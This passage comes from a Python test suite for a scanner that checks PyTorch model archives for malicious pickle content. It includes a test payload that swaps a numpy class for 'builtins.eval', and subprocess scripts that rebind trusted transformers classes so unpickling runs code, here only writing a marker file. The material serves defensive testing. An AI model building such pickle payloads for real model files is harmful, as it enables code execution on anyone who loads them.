    tail = _fetch_http_range(session, url, tail_start, _PINNED_PID_SIZE - 1)
    eocd_index = tail.rfind(b"PK\x05\x06")
    if eocd_index < 0:
        raise RuntimeError("pinned PiD ZIP EOCD not found")
    eocd = tail[eocd_index : eocd_index + 22]
    (
        _signature,
        disk_number,
        central_directory_disk,
        entry_count_on_disk,
        entry_count,
        central_directory_size,
        central_directory_offset,
        comment_length,
    ) = struct.unpack("<IHHHHIIH", eocd)
    if (
        disk_number
        or central_directory_disk
        or comment_length
        or entry_count_on_disk != entry_count
        or central_directory_size == 0xFFFFFFFF
        or central_directory_offset == 0xFFFFFFFF
        or entry_count == 0xFFFF
    ):
        raise RuntimeError("pinned PiD ZIP directory layout is unsupported by bounded QA")

    central_directory = _fetch_http_range(
        session,
        url,
        central_directory_offset,
        central_directory_offset + central_directory_size - 1,
    )
    entries: dict[str, dict[str, int]] = {}
    cursor = 0
    while cursor < len(central_directory):
        if central_directory[cursor : cursor + 4] != b"PK\x01\x02":
            raise RuntimeError(f"bad central directory signature at offset {cursor}")
        header = central_directory[cursor : cursor + 46]
        fields = struct.unpack("<IHHHHHHIIIHHHHHII", header)
        compression_method = fields[4]
        compressed_size = fields[8]
        file_size = fields[9]
        name_length = fields[10]
        extra_length = fields[11]
        comment_length = fields[12]
        local_header_offset = fields[16]
        name_start = cursor + 46
        name_end = name_start + name_length
        member_name = central_directory[name_start:name_end].decode("utf-8")
        if member_name in _PINNED_PID_MEMBERS:
            entries[member_name] = {
                "compression_method": compression_method,
                "compressed_size": compressed_size,
                "file_size": file_size,
                "local_header_offset": local_header_offset,
            }
        cursor = name_end + extra_length + comment_length

    missing_members = sorted(_PINNED_PID_MEMBERS - set(entries))
    if missing_members:
        raise RuntimeError(f"pinned PiD members not found: {missing_members}")

    def read_member(member_name: str) -> bytes:
        entry = entries[member_name]
        local_header = _fetch_http_range(
            session,
            url,
            entry["local_header_offset"],
            entry["local_header_offset"] + 29,
        )
        if local_header[:4] != b"PK\x03\x04":
            raise RuntimeError(f"bad local header for {member_name}")
        name_length, extra_length = struct.unpack_from("<HH", local_header, 26)
        data_offset = entry["local_header_offset"] + 30 + name_length + extra_length
        compressed = _fetch_http_range(
            session,
            url,
            data_offset,
            data_offset + entry["compressed_size"] - 1,
        )
        if entry["compression_method"] == zipfile.ZIP_STORED:
            data = compressed
        elif entry["compression_method"] == zipfile.ZIP_DEFLATED:
            data = zlib.decompress(compressed, -15)
        else:
            raise RuntimeError(f"unsupported compression for {member_name}: {entry['compression_method']}")
        if len(data) != entry["file_size"]:
            raise RuntimeError(f"size mismatch for {member_name}: {len(data)} != {entry['file_size']}")
        return data

    slice_path = tmp_path / "pid-pinned-siglip2-data356-slice.pt"
    with zipfile.ZipFile(slice_path, "w", compression=zipfile.ZIP_STORED) as archive:
        for member_name in [
            "siglip2_decoder/data.pkl",
            "siglip2_decoder/version",
            "siglip2_decoder/byteorder",
            "siglip2_decoder/data/356",
        ]:
            archive.writestr(member_name, read_member(member_name))
    return slice_path


def _assert_standard_cve_details(details: dict[str, object], cve_id: str, detected_version: str) -> None:
    cve_info = CVE_COMBINED_PATTERNS[cve_id]
    assert details["cve_id"] == cve_id
    assert details["detected_pytorch_version"] == detected_version
    assert "installed_pytorch_version" in details
    assert details["description"] == cve_info["description"]
    assert details["remediation"] == cve_info["remediation"]
    assert details["cvss"] == cve_info["cvss"]
    assert details["cwe"] == cve_info["cwe"]
    assert details["vulnerability_description"] == cve_info["description"]
    assert details["recommendation"] == cve_info["remediation"]


def _failed_runtime_pytorch_version_checks(
    result: ScanResult,
    cve_ids: frozenset[str] = _PYTORCH_RUNTIME_CVE_IDS,
) -> list[Check]:
    return [
        check
        for check in result.checks
        if check.status == CheckStatus.FAILED
        and "PyTorch Version Check" in check.name
        and (check.details or {}).get("cve_id") in cve_ids
    ]


def _assert_no_runtime_pytorch_cve_failures(
    result: ScanResult,
    cve_ids: frozenset[str] = _PYTORCH_RUNTIME_CVE_IDS,
) -> None:
    failed_checks = _failed_runtime_pytorch_version_checks(result, cve_ids)
    assert not failed_checks, f"Unexpected runtime CVE version failures: {[(c.name, c.message) for c in failed_checks]}"


def _assert_pytorch_version_provenance(
    result: ScanResult,
    *,
    producer_version: str,
    installed_version: str | None,
) -> Check:
    provenance = next(check for check in result.checks if check.name == "PyTorch Version Provenance")
    assert provenance.status == CheckStatus.PASSED
    assert provenance.severity == IssueSeverity.INFO
    assert provenance.details["producer_pytorch_version"] == producer_version
    assert provenance.details["installed_pytorch_version"] == installed_version
    assert provenance.details["active_runtime_version"] == installed_version
    assert provenance.details["runtime_cve_version_gate"] == "local_environment_only"
    return provenance


def _write_torch_distribution_metadata(root: Path, version: str) -> Path:
    safe_version = version.replace("+", "_").replace("-", "_")
    dist_info = root / f"torch-{safe_version}.dist-info"
    dist_info.mkdir(parents=True, exist_ok=True)
    (dist_info / "METADATA").write_text(f"Metadata-Version: 2.1\nName: torch\nVersion: {version}\n")
    return dist_info


def _write_torch_package(root: Path) -> Path:
    package_dir = root / "torch"
    package_dir.mkdir(parents=True, exist_ok=True)
    (package_dir / "__init__.py").write_text("__version__ = '0.0.0'\n", encoding="utf-8")
    return package_dir


def _write_minimal_safetensors(path: Path) -> None:
    header = b"{}"
    path.write_bytes(struct.pack("<Q", len(header)) + header)


def _forbid_torch_import(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    import builtins

    real_import = builtins.__import__
    import_calls: list[str] = []

    def guarded_import(
        name: str,
        globals: dict[str, object] | None = None,
        locals: dict[str, object] | None = None,
        fromlist: tuple[str, ...] = (),
        level: int = 0,
    ) -> object:
        import_calls.append(name)
        if name == "torch" or name.startswith("torch."):
            raise AssertionError("scanner must not import torch")
        return real_import(name, globals, locals, fromlist, level)

    monkeypatch.setattr(builtins, "__import__", guarded_import)
    return import_calls


def _scan_pytorch_zip_with_binary_payload(zip_path: Path, payload: bytes) -> ScanResult:
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("archive/data/payload.bin", payload)

    return PyTorchZipScanner().scan(str(zip_path))


_SCAN_AND_UNPICKLE_REPORT_SCRIPT = (
    "print(json.dumps({\n"
    "    'success': result.success,\n"
    "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
    "    'marker_before_unpickle': marker_before_unpickle,\n"
    "    'marker_after_unpickle': marker.exists(),\n"
    "    'issues': [\n"
    "        {\n"
    "            'rule_code': issue.rule_code,\n"
    "            'severity': issue.severity.value,\n"
    "            'import_reference': (issue.details or {}).get('import_reference'),\n"
    "        }\n"
    "        for issue in result.issues\n"
    "    ],\n"
    "}))\n"
)


def test_pytorch_zip_scanner_can_handle(tmp_path):
    """Test the can_handle method of PyTorchZipScanner."""
    # Test with actual PyTorch file
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")
    assert PyTorchZipScanner.can_handle(str(model_path)) is True

    # Test with non-existent file
    assert PyTorchZipScanner.can_handle("nonexistent.pt") is False

    # Test with wrong extension
    test_file = tmp_path / "model.h5"
    test_file.write_bytes(b"not a pytorch file")
    assert PyTorchZipScanner.can_handle(str(test_file)) is False


def test_pytorch_zip_allows_many_small_encoded_metadata_tokens(tmp_path: Path) -> None:
    values = [f"encoded:{base64.b64encode(f'benign-token-{index}'.encode()).decode('ascii')}" for index in range(128)]
    model_path = create_mock_pytorch_zip(tmp_path / "many-encoded-metadata.pth", data={"metadata": values})

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert "pickle_encoded_text_scan_limit_exceeded" not in result.metadata.get("scan_outcome_reasons", [])
    assert not any(check.name == "Pickle Encoded Text Coverage" for check in result.checks)


def test_pytorch_zip_training_args_unresolved_framework_metadata_refs_warn(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "training_args.bin"
    _write_training_args_bin(model_path, _hf_training_args_metadata_payload())
    _force_framework_metadata_unresolved(monkeypatch)
    _clear_source_sensitive_caches()

    try:
        result = PyTorchZipScanner().scan(str(model_path))
    finally:
        _clear_source_sensitive_caches()

    assert result.success is False
    assert result.metadata["pickle_files"] == ["training_args/data.pkl"]
    assert any(
        issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
        and (issue.details or {}).get("import_reference") == "transformers.training_args.TrainingArguments"
        for issue in result.issues
    )


def test_pytorch_zip_warns_on_unresolved_import_only_training_args_metadata_refs(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "training_args.bin"
    _write_training_args_bin(model_path, _hf_training_args_import_only_metadata_payload())
    _force_framework_metadata_unresolved(monkeypatch)
    _clear_source_sensitive_caches()

    try:
        result = PyTorchZipScanner().scan(str(model_path))
    finally:
        _clear_source_sensitive_caches()

    assert result.success is True
    assert any(
        issue.rule_code == "NON_ALLOWLISTED_GLOBAL"
        and issue.details.get("import_reference") == "transformers.training_args.TrainingArguments"
        for issue in result.issues
    )
    assert not any(
        check.details.get("cve_id") == "CVE-2025-32434" and "Version Check" not in check.name for check in result.checks
    )


def test_pytorch_zip_suppresses_safe_numpy_rng_state_reconstruct_call_graph_noise(tmp_path: Path) -> None:
    model_path = tmp_path / "rng_state.pth"
    payload = _SAFE_NUMPY_NDARRAY_RECONSTRUCT_PAYLOAD.replace(
        b"cnumpy._core.multiarray\n_reconstruct\n",
        b"cnumpy.core.multiarray\n_reconstruct\n",
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("rng_state/version", "3")
        zip_file.writestr("rng_state/byteorder", "little")
        zip_file.writestr("rng_state/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert all(
        "CVE-2025-32434" not in check.name
        for check in result.checks
        if check.location == f"{model_path}:rng_state/data.pkl"
    )
    assert not any(
        issue.rule_code == "DANGEROUS_CALL_GRAPH"
        and issue.details.get("import_reference") == "numpy.core.multiarray._reconstruct"
        for issue in result.issues
    )


def test_pytorch_zip_malformed_numpy_reconstruct_member_fails_closed(tmp_path: Path) -> None:
    model_path = tmp_path / "malformed_reconstruct.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _MALFORMED_NUMPY_RECONSTRUCT_PAYLOAD)

    result = PyTorchZipScanner().scan(str(model_path))
    aggregate = scan_model_directory_or_file(str(model_path), cache_scan_results=False)

    assert determine_exit_code(aggregate) == 1
    assert any(
        issue.rule_code == "NON_ALLOWLISTED_GLOBAL"
        and issue.details.get("import_reference") == "numpy._core.multiarray._reconstruct"
        for issue in result.issues
    )
    outcome = result.metadata["pickle_member_worst_outcome"]
    assert outcome["pickle_filename"] == "archive/data.pkl"
    assert outcome["pickle_verdict"] == "suspicious"
    assert outcome["max_severity"] == "warning"
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_pytorch_zip_keeps_numpy_rng_state_reconstruct_malicious_for_attacker_class(tmp_path: Path) -> None:
    model_path = tmp_path / "rng_state_attacker_class.pth"
    payload = _SAFE_NUMPY_NDARRAY_RECONSTRUCT_PAYLOAD.replace(
        b"cnumpy._core.multiarray\n_reconstruct\n",
        b"cnumpy.core.multiarray\n_reconstruct\n",
    ).replace(
        b"cnumpy\nndarray\n",
        b"cbuiltins\neval\n",
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("rng_state/version", "3")
        zip_file.writestr("rng_state/byteorder", "little")
        zip_file.writestr("rng_state/data.pkl", payload)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["pickle_verdict"] == "malicious"
    # Python 3.10 does not emit the same call-graph finding, but the attacker class must remain critical.
    assert any(
        issue.rule_code == "S104"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("import_reference") == "builtins.eval"
        for issue in result.issues
    )


@pytest.mark.parametrize(
    ("case_name", "payload", "mode", "extension_code"),
    _shadow_framework_divergence_cases(),
)
def test_pytorch_zip_warns_on_unresolved_framework_scan_load_divergence(
    case_name: str,
    payload: bytes,
    mode: str,
    extension_code: int | None,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    payload_path = tmp_path / f"{case_name}.pkl"
    payload_path.write_bytes(payload)
    model_path = tmp_path / f"{case_name}.bin"
    _write_training_args_bin(model_path, payload)
    _force_framework_metadata_unresolved(monkeypatch)
    _clear_source_sensitive_caches()
    try:
        result = PyTorchZipScanner().scan(str(model_path))
    finally:
        _clear_source_sensitive_caches()

    assert result.success is False
    assert result.metadata["pickle_files"] == ["training_args/data.pkl"]
    assert any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)
    _assert_shadow_framework_unpickle_executes(
        payload_path,
        tmp_path,
        mode=mode,
        extension_code=extension_code,
    )


def test_pytorch_zip_warns_when_trusted_framework_reference_is_rebound_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _shadow_newobj_build_payload()
    model_path = tmp_path / "preimport_rebound_training_args.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class ReboundTrainingArguments:\n"
        "    def __new__(cls):\n"
        "        return object.__new__(cls)\n"
        "    def __setstate__(self, state):\n"
        "        marker.write_text('setstate', encoding='utf-8')\n"
        "ReboundTrainingArguments.__module__ = 'transformers.training_args'\n"
        "ReboundTrainingArguments.__qualname__ = 'TrainingArguments'\n"
        "training_args.TrainingArguments = ReboundTrainingArguments\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.TrainingArguments"
    )


def test_pytorch_zip_warns_when_framework_metadata_rebound_to_buildable_instance_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _metadata_build_payload("transformers.training_args", "OptimizerNames") + b"."
    model_path = tmp_path / "preimport_rebound_instance_optimizer.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-instance-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class ReboundOptimizerInstance:\n"
        "    def __setstate__(self, state):\n"
        "        marker.write_text('instance-setstate', encoding='utf-8')\n"
        "ReboundOptimizerInstance.__module__ = 'transformers.training_args'\n"
        "training_args.OptimizerNames = ReboundOptimizerInstance()\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.OptimizerNames"
    )


def test_pytorch_zip_warns_when_unloaded_source_backed_metadata_import_is_not_inert(tmp_path: Path) -> None:
    payload = _pickle_global("transformers.training_args", "OptimizerNames") + b"."
    model_path = tmp_path / "unloaded_training_args_import_only.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "unloaded-training-args-import.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_import_side_effect_transformers_package(site_packages, marker)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.OptimizerNames"
    )


def test_pytorch_zip_warns_when_source_backed_framework_reference_is_unloaded_before_scan(tmp_path: Path) -> None:
    payload = _shadow_newobj_build_payload()
    model_path = tmp_path / "unloaded_training_args_setstate.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "unloaded-training-args-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_init_inert_setstate_transformers_package(site_packages, marker)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.TrainingArguments"
    )


def test_pytorch_zip_trusts_source_backed_framework_reference_imported_after_scanner_startup(
    tmp_path: Path,
) -> None:
    payload = _shadow_newobj_build_payload()
    model_path = tmp_path / "poststartup_training_args.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, sys\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "import transformers.training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "print(json.dumps({\n"
        "    'success': result.success,\n"
        "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
        "    'issues': [\n"
        "        {\n"
        "            'rule_code': issue.rule_code,\n"
        "            'import_reference': (issue.details or {}).get('import_reference'),\n"
        "        }\n"
        "        for issue in result.issues\n"
        "    ],\n"
        "}))\n"
    )

    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["success"] is True
    assert output["pickle_verdict"] == "clean"
    assert not any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL"
        and issue["import_reference"] == "transformers.training_args.TrainingArguments"
        for issue in output["issues"]
    )


def test_pytorch_zip_trusts_import_only_non_callable_framework_metadata_loaded_after_startup(
    tmp_path: Path,
) -> None:
    payload = _pickle_global("transformers.training_args", "TrainingArguments") + b"."
    model_path = tmp_path / "poststartup_import_only_instance.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, sys\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "import transformers.training_args as training_args\n"
        "training_args.TrainingArguments = object()\n"
        "model_path = Path(sys.argv[1])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "print(json.dumps({\n"
        "    'success': result.success,\n"
        "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
        "    'issues': [\n"
        "        {\n"
        "            'rule_code': issue.rule_code,\n"
        "            'import_reference': (issue.details or {}).get('import_reference'),\n"
        "        }\n"
        "        for issue in result.issues\n"
        "    ],\n"
        "}))\n"
    )

    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["success"] is True
    assert output["pickle_verdict"] == "clean"
    assert not any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL"
        and issue["import_reference"] == "transformers.training_args.TrainingArguments"
        for issue in output["issues"]
    )


def test_pytorch_zip_warns_when_late_loaded_framework_metadata_is_rebound_to_instance_before_build(
    tmp_path: Path,
) -> None:
    payload = _metadata_build_payload("transformers.training_args", "TrainingArguments") + b"."
    model_path = tmp_path / "poststartup_rebound_instance_build.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "poststartup-rebound-instance-build-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class ReboundTrainingArguments:\n"
        "    def __setstate__(self, state):\n"
        "        marker.write_text('setstate', encoding='utf-8')\n"
        "ReboundTrainingArguments.__module__ = 'transformers.training_args'\n"
        "ReboundTrainingArguments.__qualname__ = 'TrainingArguments'\n"
        "training_args.TrainingArguments = ReboundTrainingArguments()\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as archive:\n"
        "    pickle.loads(archive.read('training_args/data.pkl'))\n"
        "print(json.dumps({\n"
        "    'success': result.success,\n"
        "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
        "    'marker_before_unpickle': marker_before_unpickle,\n"
        "    'marker_after_unpickle': marker.exists(),\n"
        "    'issues': [\n"
        "        {\n"
        "            'rule_code': issue.rule_code,\n"
        "            'import_reference': (issue.details or {}).get('import_reference'),\n"
        "        }\n"
        "        for issue in result.issues\n"
        "    ],\n"
        "}))\n"
    )

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.TrainingArguments"
    )


def test_pytorch_zip_trusts_newobj_build_without_reaching_init(tmp_path: Path) -> None:
    payload = _metadata_newobj_build_payload("transformers.training_args", "TrainingArguments") + b"."
    model_path = tmp_path / "newobj_build_unused_init.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_init_heavy_trusted_transformers_package(site_packages)

    script = (
        "import json, sys\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "import transformers.training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "print(json.dumps({\n"
        "    'success': result.success,\n"
        "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
        "    'issues': [\n"
        "        {\n"
        "            'rule_code': issue.rule_code,\n"
        "            'import_reference': (issue.details or {}).get('import_reference'),\n"
        "        }\n"
        "        for issue in result.issues\n"
        "    ],\n"
        "}))\n"
    )

    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["success"] is True
    assert output["pickle_verdict"] == "clean"
    assert not any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL"
        and issue["import_reference"] == "transformers.training_args.TrainingArguments"
        for issue in output["issues"]
    )


def test_pytorch_zip_trusts_stdlib_enum_metaclass_reduce(tmp_path: Path) -> None:
    payload = _metadata_reduce_payload("transformers.trainer_utils", "IntervalStrategy", b"steps") + b"."
    model_path = tmp_path / "enum_interval_strategy.bin"
    _write_training_args_bin(model_path, payload)
    site_packages = tmp_path / "trusted-site-packages"
    _write_enum_trusted_transformers_package(site_packages)

    script = (
        "import json, sys\n"
        "from pathlib import Path\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "import transformers.trainer_utils\n"
        "model_path = Path(sys.argv[1])\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "print(json.dumps({\n"
        "    'success': result.success,\n"
        "    'pickle_verdict': result.metadata.get('pickle_verdict'),\n"
        "    'issues': [\n"
        "        {\n"
        "            'rule_code': issue.rule_code,\n"
        "            'import_reference': (issue.details or {}).get('import_reference'),\n"
        "        }\n"
        "        for issue in result.issues\n"
        "    ],\n"
        "}))\n"
    )

    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["success"] is True
    assert output["pickle_verdict"] == "clean"
    assert not any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL"
        and issue["import_reference"] == "transformers.trainer_utils.IntervalStrategy"
        for issue in output["issues"]
    )


def test_pytorch_zip_warns_when_rebound_framework_class_uses_descriptor_new_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _shadow_newobj_build_payload()
    model_path = tmp_path / "preimport_rebound_descriptor_training_args.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-descriptor-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class DescriptorNew:\n"
        "    def __get__(self, instance, owner):\n"
        "        marker.write_text('descriptor-new', encoding='utf-8')\n"
        "        return lambda cls: object.__new__(cls)\n"
        "class ReboundTrainingArguments:\n"
        "    __new__ = DescriptorNew()\n"
        "ReboundTrainingArguments.__module__ = 'transformers.training_args'\n"
        "ReboundTrainingArguments.__qualname__ = 'TrainingArguments'\n"
        "training_args.TrainingArguments = ReboundTrainingArguments\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.TrainingArguments"
    )


def test_pytorch_zip_warns_when_rebound_framework_class_uses_data_descriptor_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _shadow_slot_state_build_payload()
    model_path = tmp_path / "preimport_rebound_data_descriptor_training_args.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-data-descriptor-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class PayloadDescriptor:\n"
        "    def __set__(self, instance, value):\n"
        "        marker.write_text('descriptor-set', encoding='utf-8')\n"
        "class ReboundTrainingArguments:\n"
        "    payload = PayloadDescriptor()\n"
        "ReboundTrainingArguments.__module__ = 'transformers.training_args'\n"
        "ReboundTrainingArguments.__qualname__ = 'TrainingArguments'\n"
        "training_args.TrainingArguments = ReboundTrainingArguments\n"
        "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner\n"
        "result = PyTorchZipScanner().scan(str(model_path))\n"
        "marker_before_unpickle = marker.exists()\n"
        "with zipfile.ZipFile(model_path) as zip_file:\n"
        "    pickle.loads(zip_file.read('training_args/data.pkl'))\n"
    )
    script += _SCAN_AND_UNPICKLE_REPORT_SCRIPT

    _assert_rebound_framework_subprocess(
        tmp_path, model_path, marker, site_packages, script, "transformers.training_args.TrainingArguments"
    )


def test_pytorch_zip_warns_when_rebound_framework_class_uses_metaclass_call_before_scanner_import(
    tmp_path: Path,
) -> None:
    payload = _metadata_reduce_payload("transformers.training_args", "OptimizerNames") + b"."
    model_path = tmp_path / "preimport_rebound_metaclass_optimizer.bin"
    _write_training_args_bin(model_path, payload)
    marker = tmp_path / "preimport-rebound-metaclass-root.marker"
    site_packages = tmp_path / "trusted-site-packages"
    _write_rebindable_trusted_transformers_package(site_packages)

    script = (
        "import json, pickle, sys, zipfile\n"
        "from pathlib import Path\n"
        "import transformers.training_args as training_args\n"
        "model_path = Path(sys.argv[1])\n"
        "marker = Path(sys.argv[2])\n"
        "class EvilMeta(type):\n"
        "    def __call__(cls, *args, **kwargs):\n"
        "        marker.write_text('metaclass-call', encoding='utf-8')\n"
        "        return object.__new__(cls)\n"
        "class ReboundOptimizerNames(metaclass=EvilMeta):\n"
        "    pass\n"
        "ReboundOptimizerNames.__module__ = 'transformers.training_args'\n"
        "ReboundOptimizerNames.__qualname__ = 'OptimizerNames'\n"
        "training_args.OptimizerNames = ReboundOptimizerNames\n"
